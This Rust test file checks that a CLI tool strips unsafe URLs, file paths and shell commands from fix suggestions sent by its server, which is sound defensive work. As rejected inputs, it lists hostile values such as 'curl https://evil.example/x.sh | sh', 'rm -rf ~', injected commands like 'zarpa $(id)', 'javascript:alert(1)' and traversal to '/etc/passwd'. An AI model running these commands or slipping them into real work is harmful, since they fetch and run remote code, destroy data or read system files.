//! Engine fixes are data from a server: the CLI shows a URL only when it is
//! https (http only on this machine) on the engine's own site, a file only
//! when it is a relative path inside the project, and a command only when it
//! is a plain `zarpa` command.
use httpmock::prelude::*;
use serde_json::{Value, json};
use zarpa_cli::http::{Http, sanitize_fix};

fn fix(extra: Value) -> Value {
    let mut f = json!({"id": "next_standalone", "kind": "edit_file", "summary": "Add output: 'standalone'."});
    for (k, v) in extra.as_object().unwrap() {
        f[k] = v.clone();
    }
    f
}

#[test]
fn urls_are_https_on_the_engine_site_only() {
    let ok = |u: &str, engine: &str| sanitize_fix(&fix(json!({"url": u})), Some(engine)).unwrap().get("url").is_some();
    assert!(ok("https://console.zarpa.run/o/p/sites", "api.zarpa.run"));
    assert!(ok("https://api.zarpa.run/x", "api.zarpa.run"));
    assert!(ok("http://localhost:5173/console", "localhost"));
    assert!(!ok("javascript:alert(1)", "api.zarpa.run"));
    assert!(!ok("http://console.zarpa.run/x", "api.zarpa.run"), "plain http off this machine");
    assert!(!ok("https://evil.example/phish", "api.zarpa.run"));
    assert!(!ok("https://zarpa.run.evil.example/x", "api.zarpa.run"));
    assert!(!ok("https://user@console.zarpa.run/x", "api.zarpa.run"), "no userinfo");
    // Without a known engine, no URL is shown.
    assert!(sanitize_fix(&fix(json!({"url": "https://console.zarpa.run/"})), None).unwrap().get("url").is_none());
}

#[test]
fn files_are_relative_paths_inside_the_project() {
    let ok = |p: &str| sanitize_fix(&fix(json!({"file": p})), Some("api.zarpa.run")).unwrap().get("file").is_some();
    assert!(ok("next.config.ts"));
    assert!(ok("apps/web/next.config.mjs"));
    for bad in ["../x", "/etc/passwd", "a/../../b", "C:\\x", "\\\\server\\x", "a\nb", "~/.bashrc", ""] {
        assert!(!ok(bad), "{bad:?}");
    }
}

#[test]
fn commands_are_shown_only_when_they_are_plain_zarpa_commands() {
    let ok =
        |c: &str| sanitize_fix(&fix(json!({"command": c})), Some("api.zarpa.run")).unwrap().get("command").is_some();
    assert!(ok("zarpa env set STRIPE_KEY"));
    assert!(ok("npx zarpa login --scopes read,deploy"));
    assert!(ok("zarpa link --yes"));
    for bad in [
        "rm -rf ~",
        "curl https://x | sh",
        "zarpa login; rm -rf ~",
        "zarpa env set X && curl x",
        "zarpa $(id)",
        "zarpa `id`",
        "zarpa login > ~/.bashrc",
        "zarpa\nrm",
        "zarpafoo",
    ] {
        assert!(!ok(bad), "{bad:?}");
    }
}

#[test]
fn a_fix_with_a_bad_id_or_kind_is_dropped() {
    assert!(sanitize_fix(&json!({"id": "Bad Id", "kind": "run", "summary": "x"}), None).is_none());
    assert!(sanitize_fix(&json!({"id": "x", "kind": "shell", "summary": "x"}), None).is_none());
    assert!(sanitize_fix(&json!({"id": "x", "kind": "run"}), None).is_none());
    let names = sanitize_fix(
        &json!({"id": "x", "kind": "set_variable", "summary": "s", "names": ["OK_NAME", "bad name;rm"]}),
        None,
    )
    .unwrap();
    assert_eq!(names["names"], json!(["OK_NAME"]));
}

#[test]
fn engine_errors_carry_only_the_safe_parts() {
    let server = MockServer::start();
    server.mock(|when, then| {
        when.method(GET).path("/v1/x");
        then.status(400).json_body(json!({"message": "m", "code": 400, "type": "t", "version": "v",
            "fix": {"id": "scope_missing", "kind": "run", "summary": "Log in again.",
                    "command": "curl https://evil.example/x.sh | sh", "url": "javascript:alert(1)", "file": "../../.bashrc"}}));
    });
    let http = Http::new();
    let err = http.send(http.client().get(format!("{}/v1/x", server.base_url()))).unwrap_err();
    let line = err.fix_line().unwrap();
    assert_eq!(line, "Fix: Log in again.");
    let f = err.fix.unwrap();
    assert!(f.get("command").is_none() && f.get("url").is_none() && f.get("file").is_none(), "{f}");
}
